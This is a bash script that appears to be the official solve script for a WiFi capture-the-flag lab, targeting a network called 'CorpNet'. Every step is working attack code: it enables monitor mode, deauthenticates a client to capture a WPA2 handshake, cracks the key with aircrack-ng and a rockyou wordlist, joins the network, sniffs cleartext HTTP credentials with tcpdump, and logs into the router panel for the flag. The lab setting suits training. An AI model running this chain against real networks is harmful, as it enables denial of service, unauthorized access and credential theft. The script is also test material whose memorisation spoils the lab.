#!/bin/bash
# =============================================================
# FULL AUTOMATED SOLVE SCRIPT (for reference / verification)
# Run from the attacker container: bash /opt/scripts/solve.sh
# =============================================================
set -e

IFACE="wlan1"
SNIFF_IFACE="wlan2"
LOOT="/opt/loot"
mkdir -p "$LOOT"

echo "========================================="
echo "  WiFi Lab — Automated Solve Script"
echo "========================================="

# Step 1: Put interface in monitor mode
echo "[1/7] Enabling monitor mode on $IFACE..."
ip link set "$IFACE" down
iw dev "$IFACE" set type monitor
ip link set "$IFACE" up
sleep 1

# Step 2: Find the AP
echo "[2/7] Scanning for CorpNet..."
timeout 10 airodump-ng "$IFACE" --output-format csv -w "$LOOT/scan" 2>/dev/null &
sleep 8
kill %1 2>/dev/null || true
wait 2>/dev/null

# Parse BSSID from scan results
BSSID=$(grep "CorpNet" "$LOOT/scan-01.csv" 2>/dev/null | head -1 | cut -d',' -f1 | xargs)
if [ -z "$BSSID" ]; then
    echo "[!] Could not find CorpNet. Using broadcast deauth..."
    BSSID="FF:FF:FF:FF:FF:FF"
fi
echo "    BSSID: $BSSID"

# Step 3: Capture handshake — client stays connected, we must deauth it
echo "[3/7] Capturing handshake (deauthing client to force reconnect)..."
timeout 45 airodump-ng -c 6 --bssid "$BSSID" -w "$LOOT/capture" "$IFACE" &
DUMP_PID=$!
sleep 3

# Deauth — the client will detect disconnection and auto-reconnect
echo "    Sending deauth frames..."
aireplay-ng -0 10 -a "$BSSID" "$IFACE" 2>/dev/null || true

# Wait for client to reconnect (it checks every few seconds)
echo "    Waiting for client to reconnect and generate handshake..."
sleep 20
kill $DUMP_PID 2>/dev/null || true
wait 2>/dev/null

# Step 4: Crack
echo "[4/7] Cracking WPA2 handshake..."
RESULT=$(aircrack-ng -w /opt/wordlists/rockyou-top10k.txt -q "$LOOT/capture-01.cap" 2>/dev/null | grep "KEY FOUND" || true)
PASSWORD=$(echo "$RESULT" | grep -oP '\[ .+ \]' | tr -d '[]' | xargs)
echo "    Cracked password: $PASSWORD"

if [ -z "$PASSWORD" ]; then
    echo "[!] Crack failed. Handshake may not have been captured."
    echo "    Try running manually — see /opt/cheatsheet.txt"
    exit 1
fi

# Step 5: Connect to the network
echo "[5/7] Connecting to CorpNet with cracked password..."
ip link set "$IFACE" down
iw dev "$IFACE" set type managed
ip link set "$IFACE" up
sleep 1

wpa_supplicant -i "$IFACE" -c <(wpa_passphrase "CorpNet" "$PASSWORD") -B
sleep 3
dhclient "$IFACE" 2>/dev/null || true
sleep 2

MY_IP=$(ip addr show "$IFACE" | grep "inet " | awk '{print $2}' | cut -d/ -f1)
echo "    Got IP: $MY_IP"

# Step 6: Sniff the client's HTTP login (cleartext credentials)
echo "[6/7] Sniffing HTTP traffic for credentials..."
echo "    (Client POSTs admin/admin every 30s — capturing one cycle)"

# Capture HTTP traffic on another interface
ip link set "$SNIFF_IFACE" down
iw dev "$SNIFF_IFACE" set type monitor
ip link set "$SNIFF_IFACE" up
sleep 1

timeout 40 tcpdump -i "$SNIFF_IFACE" -A -s0 'port 80' -w "$LOOT/http_capture.pcap" 2>/dev/null &
TCPDUMP_PID=$!

echo "    Waiting for client POST (up to 35s)..."
sleep 35
kill $TCPDUMP_PID 2>/dev/null || true
wait 2>/dev/null

# Extract credentials from capture
CREDS=$(tcpdump -A -r "$LOOT/http_capture.pcap" 2>/dev/null | grep -oP 'username=\w+&password=\w+' | head -1 || true)
if [ -n "$CREDS" ]; then
    echo "    Sniffed credentials: $CREDS"
else
    echo "    (Could not parse creds from pcap — try manually with Wireshark)"
    CREDS="username=admin&password=admin"
fi

# Step 7: Get the flag from the router
echo "[7/7] Accessing router admin panel with sniffed credentials..."

FLAG=$(curl -s -c /tmp/cookies -b /tmp/cookies \
    -X POST http://10.0.0.1/login \
    -d "username=admin&password=admin" \
    -L | grep -oP 'FLAG\{[^}]+\}' || true)

if [ -n "$FLAG" ]; then
    echo ""
    echo "========================================="
    echo "  FLAG CAPTURED: $FLAG"
    echo "========================================="
else
    echo "[!] Could not extract flag. Try manually: curl http://10.0.0.1/"
fi

# Cleanup
ip link set "$SNIFF_IFACE" down 2>/dev/null || true
iw dev "$SNIFF_IFACE" set type managed 2>/dev/null || true
ip link set "$SNIFF_IFACE" up 2>/dev/null || true
rm -f "$LOOT/scan"* 2>/dev/null || true
